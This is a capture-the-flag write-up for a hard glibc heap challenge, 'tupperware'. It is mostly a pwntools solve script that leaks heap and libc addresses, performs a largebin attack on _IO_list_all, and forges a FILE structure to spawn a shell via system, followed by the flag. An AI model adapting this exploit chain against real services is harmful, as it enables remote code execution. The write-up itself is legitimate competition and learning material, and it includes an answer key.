# tupperware

| | |
|---|---|
| **Category** | Pwn |
| **Difficulty** | Hard |
| **Author** | Water (shuizhuimiaoman) |
| **Phase** | Wave 2 |

**Challenge Description:**

> we got the best quality containers for your notes!

---

## Solve script

```python
from pwn import *

elf = context.binary = ELF('./main_patched')
libc = ELF('./libc.so.6', checksec=False)
ld = ELF('./ld-linux-x86-64.so.2', checksec=False)

# context.log_level = 'debug'
context.terminal = 'kitty'

# p = process()
p = remote('localhost',1337)

# gdb.attach(p)

sl = lambda d: p.sendline(d)
sla = lambda r, d: p.sendlineafter(r, d)
sa = lambda r, d: p.sendafter(r,d)
s = lambda d: p.send(d)
r = lambda d: p.recv(d)
ru = lambda d: p.recvuntil(d)
rl = lambda: p.recvline()
ua = lambda d: u64(d.ljust(8, b'\x00'))

opt = lambda o: sla(b'> ',str(o).encode())
arg = lambda a: sla(b': ',str(a).encode()) if type(a) == int else sa(b': ',a)

def container(idx):
    opt(1)
    arg(idx)

def note(container_idx,note_idx,dat):
    opt(2)
    arg(container_idx)
    arg(note_idx)
    arg(dat)

def free(container_idx,note_idx):
    opt(3)
    arg(container_idx)
    arg(note_idx)

def read_bitmap(idx):
    out = 0
    for i in range(48):
        opt(2)
        arg(idx)
        arg(i)
        if r(5) == b'Enter':
            arg(b'A')
            free(idx,i)
        else:
            out += 1 << i
    return out

# heap leak
container(0)
container(1)
note(0,65,b'A')
heap = read_bitmap(1)-0x6c0
print('heap',hex(heap))

# fake unsorted linked list
container(2)
note(0,2,b'A')
container(3)
note(0,3,b'A')

note(0,4,b'A')
note(0,5,b'A')
note(0,6,p64(0x510)+p64(0x20)+b'A'*0x18+p64(0x21))
note(0,7,b'A')
container(4)
container(5)
note(0,8,b'A'*0x100+p64(0xa30)+p64(0x20)+b'A'*0x18+p64(0x21)+b'A'*0x1b8+p64(0x21)+b'A'*0x18+p64(0x21))

free(0,5)
free(0,7)
free(0,2)
free(0,3)

note(3,65,p64(0)+p64(0x511)+p64(heap+0x2940)+p64(heap+0x14f0))
note(2,66,p64(0)+p64(0xa31)+p64(heap+0xdd0)+p64(heap+0x1f20))

# libc leak
note(0,9,b'A')
note(0,10,b'A'*0x4f8+p64(0x511))
note(0,11,b'A')

note(0,12,b'A'*0x1f8+p64(0x721))
note(0,13,b'A'*0x1f8+p64(0x211)+p64(1)+p64(heap+0x2b50)+b'A'*0x1f8+p64(0x511))
free(5,0)
note(0,14,b'A'*0x308+p64(0x521))

libc.address = read_bitmap(5)-0x204d20
print('libc',hex(libc.address))

# largebin attack
def arbfree(addr):
    free(0,13)
    note(0,13,b'A'*0x200+p64(1)+p64(addr))
    free(5,0)

note(0,15,p64(0)+p64(0x431)+b'A'*0x428+p64(0x21)+b'A'*0x18+p64(0x21))
arbfree(heap+0x3790)

free(0,15)
note(0,15,p64(0)+p64(0x431)+p64(libc.sym.main_arena+0x450)*2+p64(heap+0x3780)+p64(libc.sym.__GI__IO_list_all-0x20)+b'A'*0x420+p64(0x430)+p64(0x20)+b'A'*0x18+p64(0x21))

note(0,16,p64(0)+p64(0x421)+b'A'*0x418+p64(0x21)+b'A'*0x18+p64(0x21))
arbfree(heap+0x3ca0)
note(0,17,b'A')

fs_addr = heap+0x3c90

fs = FileStructure()
fs.flags = u64(b"  " + b"sh".ljust(6, b"\x00"))
fs._IO_write_base = 0
fs._IO_write_ptr = 1
fs._lock = fs_addr+0x10 # Should be null
fs.chain = libc.sym.system
fs._codecvt = fs_addr
fs._wide_data = fs_addr - 0x48
fs.vtable = libc.sym._IO_wfile_jumps

free(0,16)
note(0,16,bytes(fs))
opt(1337)

p.interactive()

input()
```

## Flag

```text
GCTF26{idk_im_running_out_of_flag_ideas_lol}
```
